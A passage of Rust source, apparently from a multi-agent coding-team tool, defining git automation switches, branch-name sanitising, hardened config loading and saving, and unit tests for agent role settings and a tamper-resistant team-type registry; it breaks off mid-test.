
impl Git {
    /// The switches a team of `team_type` works with: an independent team (sandbox on) does every
    /// pre-merge Git steps automatically; the branch pattern and auto-merge preference are kept. A legacy Default team uses
    /// `[git]` as it is.
    pub fn for_team(&self, team_type: TeamType) -> Git {
        match team_type {
            TeamType::Independent => Git {
                auto_commit: true,
                branch_pattern: self.branch_pattern.clone(),
                auto_push: true,
                auto_open_pr: true,
                auto_merge_pr: self.auto_merge_pr,
            },
            TeamType::Default => self.clone(),
        }
    }

    /// Whether the team does the step of the git column `status` on its own.
    pub fn switch(&self, status: TaskStatus) -> bool {
        match status {
            TaskStatus::ToCommit => self.auto_commit,
            TaskStatus::ToPush => self.auto_push,
            TaskStatus::ToOpenPr => self.auto_open_pr,
            TaskStatus::ToMerge => self.auto_merge_pr,
            _ => true,
        }
    }

    /// These switches with the steps the workspace cannot do turned OFF: push and the pull
    /// request steps without a remote, the pull request steps without `gh`.
    pub fn effective(&self, caps: GitCaps) -> Git {
        Git {
            auto_commit: self.auto_commit,
            branch_pattern: self.branch_pattern.clone(),
            auto_push: self.auto_push && caps.remote,
            auto_open_pr: self.auto_open_pr && caps.remote && caps.gh,
            auto_merge_pr: self.auto_merge_pr && caps.remote && caps.gh,
        }
    }

    /// The first git column after `from` whose step the team does not do on its own (switch OFF,
    /// or `caps` lacks what it needs), else Done. `from` is Review or a git column.
    pub fn stop_after(&self, from: TaskStatus, caps: GitCaps) -> TaskStatus {
        let git = self.effective(caps);
        TaskStatus::GIT_STAGES
            .into_iter()
            .find(|col| col.index() > from.index() && !git.switch(*col))
            .unwrap_or(TaskStatus::Done)
    }

    /// Why a card stops in the git column `status`: `auto-push OFF`, `no git remote` or
    /// `gh not found`. `None` when nothing stops it there.
    pub fn stop_reason(&self, status: TaskStatus, caps: GitCaps) -> Option<String> {
        let name = match status {
            TaskStatus::ToCommit => "commit",
            TaskStatus::ToPush => "push",
            TaskStatus::ToOpenPr => "open-PR",
            TaskStatus::ToMerge => "merge-PR",
            _ => return None,
        };
        if !self.switch(status) {
            Some(format!("auto-{name} OFF"))
        } else if self.effective(caps).switch(status) {
            None
        } else if !caps.remote {
            Some("no git remote".into())
        } else {
            Some("gh not found".into())
        }
    }

    /// The steps the card passed, meaning the git columns from `from` (inclusive, when it is a git column)
    /// up to `to` (exclusive): `commit`, `push`, `open_pr`, `merge_pr`.
    pub fn steps_between(&self, from: TaskStatus, to: TaskStatus) -> Vec<&'static str> {
        let start = if from.is_git_stage() { from.index() } else { from.index() + 1 };
        TaskStatus::GIT_STAGES
            .into_iter()
            .filter(|col| col.index() >= start && col.index() < to.index())
            .filter_map(|col| col.git_step())
            .collect()
    }

    /// The branch pattern in use: `branch_pattern`, else `DEFAULT_BRANCH_PATTERN`.
    pub fn pattern(&self) -> &str {
        match self.branch_pattern.trim() {
            "" => DEFAULT_BRANCH_PATTERN,
            pattern => pattern,
        }
    }

    /// The branch of the task `key` (`JGT-31`) titled `title`: the pattern with `{key}`, `{slug}`
    /// and `{title}` replaced, cleaned up into a valid git branch name. Falls back to `jgt/<key>`
    /// when nothing is left or the name is `main`, `master` or `HEAD`.
    pub fn branch_name(&self, key: &str, title: &str) -> String {
        let key = key.trim().to_lowercase();
        let title_words: String = title.split_whitespace().collect::<Vec<_>>().join("-");
        let mut title_capped: String = title_words.chars().take(TITLE_MAX).collect();
        title_capped = title_capped.trim_end_matches('-').to_string();
        let name = self
            .pattern()
            .replace("{key}", &key)
            .replace("{slug}", &slug(&title_words))
            .replace("{title}", &title_capped);
        let name = clean_branch(&name);
        let reserved = ["main", "master", "head"].iter().any(|r| name.eq_ignore_ascii_case(r));
        if name.is_empty() || name == "@" || reserved {
            return format!("jgt/{key}");
        }
        name
    }

    pub fn policy_text(&self) -> String {
        let line = |name: &str, on: bool, does: &str| {
            if on {
                format!("{name}: ON ({does} without asking)")
            } else {
                format!("{name}: OFF (ask first)")
            }
        };
        [
            line("auto-commit", self.auto_commit, "commit on the task's own branch"),
            format!("branch pattern: {}", self.pattern()),
            line("auto-push", self.auto_push, "push the task branch"),
            line("auto-open-PR", self.auto_open_pr, "open the pull request"),
            line("auto-merge-PR", self.auto_merge_pr, "merge the pull request once its checks pass"),
            "Always: reviewer approval (card past Review) before any commit, push or pull request, unless the Coordinator skipped the review for a simple task (card log says \"review skipped: <reason>\").".to_string(),
            "Never: commit, merge or push on main; force-push.".to_string(),
        ]
        .join("\n")
    }
}

/// Lowercase a-z, 0-9 and `-`, at most `SLUG_MAX` characters.
fn slug(title: &str) -> String {
    let mut out = String::new();
    for c in title.chars() {
        if c.is_ascii_alphanumeric() {
            out.push(c.to_ascii_lowercase());
        } else if !out.is_empty() && !out.ends_with('-') {
            out.push('-');
        }
    }
    out.truncate(SLUG_MAX);
    out.trim_end_matches('-').to_string()
}

/// `name` as a valid git branch name (`git check-ref-format`): only `[A-Za-z0-9._/-]`, with any other
/// characters converted to `-` and repeated `-` collapsed. No `..`, `@{` or `//`, no part that
/// starts or ends with `.` or `-` or ends with `.lock`, and capped at `BRANCH_MAX` characters.
fn clean_branch(name: &str) -> String {
    let mut cleaned = String::new();
    for c in name.chars() {
        if c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '/' {
            cleaned.push(c);
        } else if !cleaned.ends_with('-') {
            cleaned.push('-');
        }
    }
    while cleaned.contains("..") {
        cleaned = cleaned.replace("..", ".");
    }
    cleaned = cleaned.replace("@{", "@");
    let edge = |c: char| c == '.' || c == '-';
    let parts: Vec<&str> = cleaned
        .split('/')
        .map(|part| {
            let mut part = part.trim_matches(edge);
            while let Some(rest) = part.strip_suffix(".lock") {
                part = rest.trim_end_matches(edge);
            }
            part
        })
        .filter(|part| !part.is_empty())
        .collect();
    let mut result = parts.join("/");
    if result.len() > BRANCH_MAX {
        result.truncate(BRANCH_MAX);
        while result.ends_with(".lock")
            || result.ends_with('/')
            || result.ends_with('.')
            || result.ends_with('-')
        {
            if let Some(rest) = result.strip_suffix(".lock") {
                result = rest.to_string();
            } else {
                result.pop();
            }
        }
    }
    result
}

impl Config {
    pub fn load() -> Config {
        Self::load_from(&crate::paths::config_path())
    }

    /// Reads persisted settings without following symlinks or replacing unreadable or invalid data with defaults.
    pub fn try_load_from(path: &Path) -> std::io::Result<Config> {
        use std::io::Read;

        let metadata = std::fs::symlink_metadata(path)?;
        if !metadata.file_type().is_file() {
            return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "settings are not a regular file"));
        }
        let mut options = std::fs::OpenOptions::new();
        options.read(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.custom_flags(libc::O_NOFOLLOW);
        }
        let mut file = options.open(path)?;
        if !file.metadata()?.is_file() {
            return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "settings are not a regular file"));
        }
        let mut text = String::new();
        file.read_to_string(&mut text)?;
        let value: toml::Value = toml::from_str(&text).map_err(|error| std::io::Error::new(std::io::ErrorKind::InvalidData, error))?;
        let git = value.get("git").and_then(toml::Value::as_table).ok_or_else(|| std::io::Error::new(std::io::ErrorKind::InvalidData, "settings are missing the git policy"))?;
        if git.get("auto_merge_pr").and_then(toml::Value::as_bool).is_none() {
            return Err(std::io::Error::new(std::io::ErrorKind::InvalidData, "settings have an incomplete git policy: auto_merge_pr"));
        }
        toml::from_str(&text).map_err(|error| std::io::Error::new(std::io::ErrorKind::InvalidData, error))
    }

    /// Persists defaults only when no settings file exists, without replacing a concurrent writer.
    pub fn try_create_default_if_missing(path: &Path) -> std::io::Result<Config> {
        use std::io::Write;
        use std::sync::atomic::{AtomicU64, Ordering};

        static NEXT_TEMP: AtomicU64 = AtomicU64::new(0);

        let parent = path.parent().unwrap_or_else(|| Path::new("."));
        std::fs::create_dir_all(parent)?;
        let config = Config::default();
        let text = toml::to_string_pretty(&config).map_err(std::io::Error::other)?;
        let mut temp_path = path.as_os_str().to_os_string();
        temp_path.push(format!(
            ".{}.{}.tmp",
            std::process::id(),
            NEXT_TEMP.fetch_add(1, Ordering::Relaxed)
        ));
        let temp_path = PathBuf::from(temp_path);
        let mut options = std::fs::OpenOptions::new();
        options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.mode(0o600);
        }
        let result = (|| {
            let mut file = options.open(&temp_path)?;
            file.write_all(text.as_bytes())?;
            file.sync_all()?;
            match std::fs::hard_link(&temp_path, path) {
                Ok(()) => {
                    std::fs::File::open(parent)?.sync_all()?;
                    Ok(config)
                }
                Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => Self::try_load_from(path),
                Err(error) => Err(error),
            }
        })();
        let _ = std::fs::remove_file(temp_path);
        result
    }

    pub fn load_from(path: &Path) -> Config {
        match std::fs::read_to_string(path) {
            Ok(text) => toml::from_str(&text).unwrap_or_else(|e| {
                eprintln!("jg-team-dev: ignoring invalid {}: {e}", path.display());
                Config::default()
            }),
            Err(_) => Config::default(),
        }
    }

    pub fn save(&self) -> std::io::Result<()> {
        use std::io::Write;
        use std::os::unix::fs::OpenOptionsExt;
        use std::sync::atomic::{AtomicU64, Ordering};
        static NEXT: AtomicU64 = AtomicU64::new(0);
        let path = crate::paths::config_path();
        if let Some(dir) = path.parent() {
            std::fs::create_dir_all(dir)?;
        }
        let mut settings = self.clone();
        if crate::registry::independent_only(&crate::paths::data_dir())? {
            settings.git.auto_commit = false;
            settings.git.auto_push = false;
            settings.git.auto_open_pr = false;
        }
        let text = toml::to_string_pretty(&settings).map_err(std::io::Error::other)?;
        let temp = path.with_extension(format!("tmp-{}-{}", std::process::id(), NEXT.fetch_add(1, Ordering::Relaxed)));
        let result = (|| {
            let mut file = std::fs::OpenOptions::new().write(true).create_new(true).mode(0o600).open(&temp)?;
            file.write_all(text.as_bytes())?;
            file.sync_all()?;
            std::fs::rename(&temp, &path)?;
            if let Some(parent) = path.parent() { std::fs::File::open(parent)?.sync_all()?; }
            Ok(())
        })();
        if result.is_err() { let _ = std::fs::remove_file(&temp); }
        result
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::COORDINATOR;

    struct TempDir(PathBuf);

    impl TempDir {
        fn new() -> Self {
            static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
            let path = std::env::temp_dir().join(format!(
                "jgt-team-config-{}-{}",
                std::process::id(),
                NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
            ));
            let _ = std::fs::remove_dir_all(&path);
            std::fs::create_dir_all(&path).unwrap();
            Self(path)
        }
    }

    impl Drop for TempDir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    #[test]
    fn the_most_specific_setting_wins() {
        let user: Config = toml::from_str(
            r#"
            [team]
            model = "opus"
            [team.skills.coder]
            model = "sonnet"
            effort = "high"
            [team.skills.git-coder]
            allowed_tools = ["Bash(cargo test:*)"]
            "#,
        )
        .unwrap();
        let project: ProjectConfig = toml::from_str(
            r#"
            [team]
            effort = "low"
            [team.skills.coder]
            model = "haiku"
            "#,
        )
        .unwrap();
        let coder = user.team.resolve("coder", &project.team).0;
        // The project's coder model, the user's coder effort (both on claude-code); `[team]` is
        // below the role.
        assert_eq!((coder.harness, coder.model.as_str(), coder.effort.as_str()), (Harness::ClaudeCode, "haiku", "high"));
        // `allowed_tools` alone does not replace the role's built-in harness, model and effort.
        let git_coder = user.team.resolve("git-coder", &ProjectTeam::default()).0;
        assert_eq!((git_coder.model.as_str(), git_coder.effort.as_str()), ("sonnet", "low"));
        assert_eq!(git_coder.allowed_tools, ["Bash(cargo test:*)"]);
        assert_eq!(git_coder.permission_mode, "auto");
        assert_eq!(git_coder.compact_window, None);
    }

    #[test]
    fn the_coordinator_compacts_last_unless_told_otherwise() {
        let none = ProjectTeam::default();
        let team = Config::default().team;
        assert_eq!(team.resolve("coordinator", &none).0.compact_window, Some(COORDINATOR_COMPACT_WINDOW));
        let user: Config = toml::from_str(
            "[team.skills.coordinator]\ncompact_window = 0\n[team.skills.coder]\ncompact_window = 5000\n",
        )
        .unwrap();
        assert_eq!(user.team.resolve("coordinator", &none).0.compact_window, None);
        assert_eq!(user.team.resolve("coder", &none).0.compact_window, Some(COMPACT_WINDOW_RANGE.0));
    }

    #[test]
    fn the_coordinator_resets_below_its_compact_window_unless_turned_off() {
        let none = ProjectTeam::default();
        let team = Config::default().team;
        let (coordinator, warnings) = team.resolve(COORDINATOR, &none);
        assert_eq!(coordinator.reset_window, Some(COORDINATOR_RESET_WINDOW));
        assert!(coordinator.reset_window < coordinator.compact_window);
        assert!(warnings.is_empty());
        assert_eq!(team.resolve("coder", &none).0.reset_window, None);
        assert_eq!(team.resolve(crate::team::SPEC_BUILDER, &none).0.reset_window, None);

        let off: Config = toml::from_str("[team.skills.coordinator]\nreset_window = 0\n").unwrap();
        assert_eq!(off.team.resolve(COORDINATOR, &none).0.reset_window, None);

        // Only the Coordinator resets; a worker's value is ignored.
        let set: Config =
            toml::from_str("[team.skills.coordinator]\nreset_window = 60000\n[team.skills.coder]\nreset_window = 5000\n")
                .unwrap();
        assert_eq!(set.team.resolve(COORDINATOR, &none).0.reset_window, Some(60_000));
        assert_eq!(set.team.resolve("coder", &none).0.reset_window, None);

        // A project's value wins over the user's.
        let project: ProjectConfig = toml::from_str("[team.skills.coordinator]\nreset_window = 70000\n").unwrap();
        assert_eq!(set.team.resolve(COORDINATOR, &project.team).0.reset_window, Some(70_000));

        // A reset window at or above the compact window is kept, with a warning.
        let late: Config = toml::from_str("[team.skills.coordinator]\nreset_window = 1000000\n").unwrap();
        let (coordinator, warnings) = late.team.resolve(COORDINATOR, &none);
        assert_eq!(coordinator.reset_window, Some(1_000_000));
        assert!(warnings.iter().any(|w| w.contains("reset_window 1000000")), "{warnings:?}");
    }

    #[test]
    fn codex_coordinators_ignore_global_and_project_reset_limits() {
        let user: Config = toml::from_str(
            "[team.skills.coordinator]\nharness = \"codex\"\nreset_window = 20000\n",
        ).unwrap();
        let project: ProjectConfig = toml::from_str(
            "[team.skills.coordinator]\nreset_window = 10000\n",
        ).unwrap();
        let (settings, warnings) = user.team.resolve(COORDINATOR, &project.team);
        assert_eq!(settings.harness, Harness::Codex);
        assert_eq!(settings.reset_window, None);
        assert!(warnings.iter().all(|warning| !warning.contains("reset_window")));
        assert_eq!(user.team.resolve(crate::team::SPEC_BUILDER, &project.team).0.reset_window, None);
    }

    #[test]
    fn roles_get_their_built_in_defaults() {
        let team = Config::default().team;
        let none = ProjectTeam::default();
        let get = |role: &str| team.resolve(role, &none).0;
        let coder = get("coder");
        assert_eq!(coder.describe("coder"), "coder · Antigravity · gemini-3.8-flash-medium · medium");
        let fallback = coder.on_fallback().unwrap();
        assert_eq!(fallback.describe("coder"), "coder · Claude Code · sonnet · medium");
        assert_eq!(get(COORDINATOR).describe("c"), "c · Claude Code · opus · medium");
        assert_eq!(get("reviewer").describe("r"), "r · Claude Code · opus · medium");
        assert_eq!(get("git-coder").describe("g"), "g · Claude Code · sonnet · low");
        assert!(get("git-coder").on_fallback().is_none());
        assert!(team.warnings(None).is_empty(), "{:?}", team.warnings(None));
    }

    #[test]
    fn harness_model_and_effort_resolve_as_one_unit() {
        let none = ProjectTeam::default();
        // `[team]` is below the role default: the coder stays on Antigravity with the agy model.
        let user: Config = toml::from_str("[team]\nmodel = \"opus\"\neffort = \"low\"\n").unwrap();
        let coder = user.team.resolve("coder", &none).0;
        assert_eq!(coder.describe("coder"), "coder · Antigravity · gemini-3.8-flash-medium · medium");
        // Without agy the role's fallback is taken whole, not mixed with `[team]`.
        assert_eq!(coder.on_fallback().unwrap().describe("coder"), "coder · Claude Code · sonnet · medium");
        assert_eq!(user.team.resolve("reviewer", &none).0.describe("r"), "r · Claude Code · opus · medium");
        assert_eq!(user.team.resolve("git-coder", &none).0.describe("g"), "g · Claude Code · sonnet · low");
        // A role model without a harness runs on claude-code, never on the default's Antigravity.
        let user: Config = toml::from_str("[team.skills.coder]\nmodel = \"x\"\n").unwrap();
        let coder = user.team.resolve("coder", &none).0;
        assert_eq!((coder.harness, coder.model.as_str(), coder.effort.as_str()), (Harness::ClaudeCode, "x", "medium"));
        // A project role effort without a harness does not inherit the user's coder model on agy.
        let user: Config = toml::from_str("[team.skills.coder]\nharness = \"antigravity\"\nmodel = \"m\"\n").unwrap();
        let project: ProjectConfig = toml::from_str("[team.skills.coder]\neffort = \"low\"\n").unwrap();
        let coder = user.team.resolve("coder", &project.team).0;
        assert_eq!(coder.describe("c"), "c · Claude Code · opus · low");
        // A role without a built-in default takes `[team]`.
        let user: Config = toml::from_str("[team]\nharness = \"opencode\"\nmodel = \"p/m\"\n").unwrap();
        assert_eq!(user.team.resolve("other", &none).0.describe("o"), "o · opencode · p/m · medium");
    }

    #[test]
    fn invalid_settings_fall_back_with_a_warning() {
        let user: Config = toml::from_str(
            r#"
            [team.skills.coder]
            effort = "hihg"
            [team.skills.coordinator]
            harness = "opencode"
            [team.skills.git-coder]
            harness = "aider"
            [team.skills.reviewer]
            harness = "opencode"
            effort = "max"
            "#,
        )
        .unwrap();
        let none = ProjectTeam::default();
        let (coder, w) = user.team.resolve("coder", &none);
        assert_eq!(coder.effort, "medium");
        assert_eq!(w, ["coder: unknown effort `hihg` (use low, medium, high, xhigh, max, ultra); using medium"]);
        let (coordinator, w) = user.team.resolve(COORDINATOR, &none);
        assert_eq!(coordinator.harness, Harness::ClaudeCode);
        assert!(w.iter().any(|w| w.contains("Claude Code or Codex only")), "{w:?}");
        let (git_coder, w) = user.team.resolve("git-coder", &none);
        assert_eq!(git_coder.harness, Harness::ClaudeCode);
        assert!(w.iter().any(|w| w.contains("unknown harness `aider`")), "{w:?}");
        // OpenCode has no effort we can map: the level stays, the flag is dropped at launch.
        let (reviewer, w) = user.team.resolve("reviewer", &none);
        assert_eq!((reviewer.harness, reviewer.effort.as_str()), (Harness::Opencode, "max"));
        assert!(w.iter().all(|w| !w.starts_with("reviewer")), "{w:?}");
        let all = user.team.warnings(None);
        assert!(all.iter().any(|w| w.starts_with("coordinator:")) && all.iter().any(|w| w.starts_with("git-coder:")));
    }

    #[test]
    fn claude_ds_runs_workers_but_never_the_coordinator() {
        let user: Config = toml::from_str(
            "[team.skills.coordinator]\nharness = \"claude-ds\"\n[team.skills.coder]\nharness = \"claude-ds\"\nmodel = \"deepseek\"\n",
        )
        .unwrap();
        let none = ProjectTeam::default();
        let (coordinator, w) = user.team.resolve(COORDINATOR, &none);
        assert_eq!(coordinator.harness, Harness::ClaudeCode);
        assert_eq!(w, ["coordinator: the Coordinator runs on Claude Code or Codex only, not Claude DS; using claude-code"]);
        let (coder, w) = user.team.resolve("coder", &none);
        assert_eq!((coder.harness, coder.model.as_str(), coder.effort.as_str()), (Harness::ClaudeDs, "deepseek", "medium"));
        assert!(w.is_empty(), "{w:?}");
    }

    #[test]
    fn legacy_verifier_and_tester_skills_in_config_do_not_break_loading() {
        let toml_str = r#"
        [team]
        model = "opus"
        [team.skills.verifier]
        model = "haiku"
        [team.skills.tester]
        model = "haiku"
        "#;
        let user: Config = toml::from_str(toml_str).unwrap();
        assert!(user.team.skills.contains_key("verifier"));
        assert!(user.team.skills.contains_key("tester"));
        let warnings = user.team.warnings(None);
        assert!(warnings.is_empty(), "unexpected warnings: {warnings:?}");
    }

    #[test]
    fn the_git_coder_defaults_to_claude_code_sonnet_low() {
        let team = Config::default().team;
        let (git_coder, warnings) = team.resolve("git-coder", &ProjectTeam::default());
        assert_eq!(
            (git_coder.harness, git_coder.model.as_str(), git_coder.effort.as_str()),
            (Harness::ClaudeCode, "sonnet", "low")
        );
        assert!(git_coder.on_fallback().is_none());
        assert!(warnings.is_empty(), "{warnings:?}");
        // The Coordinator can start it and the config may set it as a role.
        assert!(crate::team::WORKER_SKILLS.contains(&"git-coder"));
        assert!(roles().any(|role| role == "git-coder"));
    }

    #[test]
    fn git_coder_skill_in_config_loads_silently() {
        let user: Config = toml::from_str("[team.skills.git-coder]\nmodel = \"sonnet\"\neffort = \"low\"\n").unwrap();
        assert!(user.team.skills.contains_key("git-coder"));
        assert!(user.team.warnings(None).is_empty());
    }

    #[test]
    fn wip_limit_defaults_to_one_and_the_project_overrides_it() {
        let user = Config::default();
        assert_eq!(user.team.resolve_wip_limit(&ProjectTeam::default()), 1);
        let user: Config = toml::from_str("[team]\nwip_limit = 2\n").unwrap();
        assert_eq!(user.team.resolve_wip_limit(&ProjectTeam::default()), 2);
        let project: ProjectConfig = toml::from_str("[team]\nwip_limit = 3\neffort = \"low\"\n").unwrap();
        assert_eq!(user.team.resolve_wip_limit(&project.team), 3);
        assert_eq!(project.team.defaults.effort.as_deref(), Some("low"));
        let too_many: ProjectConfig = toml::from_str("[team]\nwip_limit = 9\n").unwrap();
        assert_eq!(user.team.resolve_wip_limit(&too_many.team), 3);
        let zero: Config = toml::from_str("[team]\nwip_limit = 0\n").unwrap();
        assert_eq!(zero.team.resolve_wip_limit(&ProjectTeam::default()), 1);
    }

    #[test]
    fn the_host_registry_keeps_an_independent_team_independent() {
        let root = std::env::temp_dir().join(format!("jgt-team-type-read-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let data_dir = root.join("data");
        let config_path = root.join(".team/config.toml");
        std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
        std::fs::write(&config_path, "[team]\ntype = \"independent\"\n").unwrap();

        let team = Config::default().team;
        // The first host-side read adopts the project's own type once.
        assert_eq!(team.team_type_in(&data_dir, &root), TeamType::Independent);

        // The project folder is writable by the sandbox: changing the project config cannot change
        // the sandbox decision.
        std::fs::write(&config_path, "[team]\ntype = \"default\"\npermission_mode = \"bypassPermissions\"\n").unwrap();
        assert_eq!(team.team_type_in(&data_dir, &root), TeamType::Independent);
        assert!(crate::sandbox::is_independent_in(&data_dir, &root));
        assert_eq!(team.for_skill_in(&data_dir, "coder", &root).permission_mode, "bypassPermissions");

        // A project with no team config, or with a default type, reads as default. It is not
        // written to the registry by a read; the host records it when it starts the team.
        let other = std::env::temp_dir().join(format!("jgt-team-type-read-other-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&other);
        std::fs::create_dir_all(&other).unwrap();
        assert_eq!(team.team_type_in(&data_dir, &other), TeamType::Default);
        assert_eq!(crate::registry::team_type(&data_dir, &other).unwrap(), None);
        team.register_in(&data_dir, &other).unwrap();
        assert_eq!(crate::registry::team_type(&data_dir, &other).unwrap(), Some(TeamType::Default));
        let _ = std::fs::remove_dir_all(&other);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_valid_legacy_independent_setting_is_migrated_once() {
        let temp = TempDir::new();
        let data_dir = temp.0.join("data");
        let project = temp.0.join("project");
        std::fs::create_dir_all(project.join(".team")).unwrap();
        std::fs::write(project.join(".team/config.toml"), "[team]\ntype = \"independent\"\n").unwrap();

        let team = Config::default().team;
        assert_eq!(team.try_team_type_in(&data_dir, &project).unwrap(), TeamType::Independent);
        assert_eq!(crate::registry::team_type(&data_dir, &project).unwrap(), Some(TeamType::Independent));
        assert!(data_dir.join("teams.toml.initialized").is_file());
    }

    #[test]
    fn loss_of_an_initialized_registry_fails_closed_after_config_downgrade() {
        let temp = TempDir::new();
        let data_dir = temp.0.join("data");
        let project = temp.0.join("project");
        std::fs::create_dir_all(project.join(".team")).unwrap();
        let config_path = project.join(".team/config.toml");
        std::fs::write(&config_path, "[team]\ntype = \"independent\"\n").unwrap();

        let team = Config::default().team;
        assert_eq!(team.register_in(&data_dir, &project).unwrap(), TeamType::Independent);
        std::fs::write(&config_path, "[team]\ntype = \"default\"\n").unwrap();
        std::fs::remove_file(crate::registry::file(&data_dir)).unwrap();

        assert_eq!(
            team.try_team_type_in(&data_dir, &project).unwrap_err().kind(),
            std::io::ErrorKind::InvalidData
        );
        assert!(crate::sandbox::try_is_independent_in(&data_dir, &project).is_err());
    }

    #[test]
    fn a_sandbox_writable_default_setting_cannot_downgrade_a_registered_team() {
        let temp = TempDir::new();
        let data_dir = temp.0.join("data");
        let project = temp.0.join("project");
        std::fs::create_dir_all(project.join(".team")).unwrap();
        let config_path = project.join(".team/config.toml");
        std::fs::write(&config_path, "[team]\ntype = \"independent\"\n").unwrap();

        let team = Config::default().team;
        assert_eq!(team.register_in(&data_dir, &project).unwrap(), TeamType::Independent);
        std::fs::write(&config_path, "[team]\ntype = \"default\"\n").unwrap();

        assert_eq!(team.try_team_type_in(&data_dir, &project).unwrap(), TeamType::Independent);
    }

    #[test]
    fn a_corrupt_registry_cannot_be_replaced_by_project_config() {
        let temp = TempDir::new();
        let data_dir = temp.0.join("data");
        let project = temp.0.join("project");
        std::fs::create_dir_all(project.join(".team")).unwrap();
        std::fs::create_dir_all(&data_dir).unwrap();
        std::fs::write(project.join(".team/config.toml"), "[team]\ntype = \"default\"\n").unwrap();
        std::fs::write(crate::registry::file(&data_dir), "[teams\n").unwrap();

        assert_eq!(
            Config::default().team.try_team_type_in(&data_dir, &project).unwrap_err().kind(),
            std::io::ErrorKind::InvalidData
        );
        assert!(crate::sandbox::try_is_independent_in(&data_dir, &project).is_err());
    }

    #[test]
    fn default_teams_keep_project_permission_modes_and_independent_teams_ignore_them() {
        let root = std::env::temp_dir().join(format!("jgt-team-type-modes-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let data_dir = root.join("data");
        std::fs::create_dir_all(root.join(".team")).unwrap();
        std::fs::write(
            root.join(".team/config.toml"),
            "[team]\npermission_mode = \"plan\"\n\n[team.skills.coder]\npermission_mode = \"bypassPermissions\"\n",
        )
        .unwrap();

        let team = Config::default().team;
        // A default team resolves the project's permission modes exactly as before the sandbox.
        assert_eq!(team.register_in(&data_dir, &root).unwrap(), TeamType::Default);
        assert_eq!(team.for_skill_in(&data_dir, "coder", &root).permission_mode, "bypassPermissions");
        assert_eq!(team.for_skill_in(&data_dir, "reviewer", &root).permission_mode, "plan");

        // An independent team runs allow-everything from the host, whatever the project config
        // asks for.
        team.set_team_type_in(&data_dir, &root, TeamType::Independent).unwrap();
        assert_eq!(team.for_skill_in(&data_dir, "coder", &root).permission_mode, "bypassPermissions");
        assert_eq!(team.for_skill_in(&data_dir, COORDINATOR, &root).permission_mode, "bypassPermissions");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn nested_project_configs_do_not_change_the_team_type() {
        let root = std::env::temp_dir().join(format!("jgt-team-type-nested-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let data_dir = root.join("data");
        std::fs::create_dir_all(&root).unwrap();
        let team = Config::default().team;
        team.set_team_type_in(&data_dir, &root, TeamType::Default).unwrap();

        // A nested config under the project (a worktree, or a plain subfolder) cannot make a
        // default team independent.
        for nested in [root.join(".team/worktrees/jgt-1"), root.join("sub")] {
            std::fs::create_dir_all(nested.join(".team")).unwrap();
            std::fs::write(nested.join(".team/config.toml"), "[team]\ntype = \"independent\"\n").unwrap();
            assert_eq!(team.team_type_in(&data_dir, &nested), TeamType::Default);
        }

        // Just as little when the project itself is independent.
        team.set_team_type_in(&data_dir, &root, TeamType::Independent).unwrap();
        let nested = root.join(".team/worktrees/jgt-1");
        std::fs::write(nested.join(".team/config.toml"), "[team]\ntype = \"default\"\n").unwrap();
        assert_eq!(team.team_type_in(&data_dir, &nested), TeamType::Independent);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn project_team_type_write_preserves_other_config_keys_and_round_trips() {
        let root = std::env::temp_dir().join(format!("jgt-team-type-write-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let data_dir = root.join("data");
        std::fs::create_dir_all(&root).unwrap();
        let config_path = root.join(".team/config.toml");
        std::fs::create_dir_all(config_path.parent().unwrap()).unwrap();
        std::fs::write(
            &config_path,
            "[other]\nkey = \"keep\"\n\n[team]\nwip_limit = 2\n\n[team.skills.coder]\nmodel = \"sonnet\"\n",
        )
        .unwrap();

        let team = Config::default().team;
        team.set_team_type_in(&data_dir, &root, TeamType::Independent).unwrap();
        assert_eq!(team.team_type_in(&data_dir, &root), TeamType::Independent);
        let independent: toml::Value = toml::from_str(&std::fs::read_to_string(&config_path).unwrap()).unwrap();
        assert_eq!(independent["other"]["key"].as_str(), Some("keep"));
        assert_eq!(independent["team"]["wip_limit"].as_integer(), Some(2));
        assert_eq!(independent["team"]["skills"]["coder"]["model"].as_str(), Some("sonnet"));
        assert_eq!(independent["team"]["type"].as_str(), Some("independent"));
        assert_eq!(crate::registry::team_type(&data_dir, &root).unwrap(), Some(TeamType::Independent));

        team.set_team_type_in(&data_dir, &root, TeamType::Default).unwrap();
        assert_eq!(team.team_type_in(&data_dir, &root), TeamType::Default);
        let default: toml::Value = toml::from_str(&std::fs::read_to_string(&config_path).unwrap()).unwrap();
        assert_eq!(default["other"]["key"].as_str(), Some("keep"));
        assert_eq!(default["team"]["wip_limit"].as_integer(), Some(2));
        assert_eq!(default["team"]["skills"]["coder"]["model"].as_str(), Some("sonnet"));
        assert_eq!(default["team"]["type"].as_str(), Some("default"));
        assert_eq!(crate::registry::team_type(&data_dir, &root).unwrap(), Some(TeamType::Default));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn the_project_file_is_found_from_a_worktree() {
        let root = std::env::temp_dir().join(format!("jgt-cfg-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let data_dir = root.join("data");
        let wt = root.join(".team/worktrees/fix");
        std::fs::create_dir_all(&wt).unwrap();
        assert_eq!(project_config_path(&wt), None);
        std::fs::write(root.join(".team/config.toml"), "[team.skills.coder]\nmodel = \"sonnet\"\n").unwrap();
        assert_eq!(project_config_path(&wt), Some(root.join(".team/config.toml")));
        let team = Config::default().team;
        assert_eq!(team.for_skill_in(&data_dir, "coder", &wt).model, "sonnet");
